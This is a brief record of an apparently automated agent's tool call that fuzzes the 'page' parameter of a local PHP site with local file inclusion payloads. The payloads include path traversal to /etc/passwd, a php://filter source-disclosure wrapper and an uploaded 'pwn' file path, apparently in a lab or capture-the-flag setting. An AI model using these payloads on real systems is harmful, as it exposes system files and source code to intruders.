# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":8,"regexp-match":"(root:|attempt|Warning|Page|page)","url":"http://127.0.0.1:32826/index.php?page={{params(p)}}","variables":{"p":["1","2","3","../../../../etc/passwd","/etc/passwd","php://filter/convert.base64-encode/resource=index.php","posts/uploads/pwn","uploads/pwn"]}},"identifier":"index_page_lfi_probe"}
```

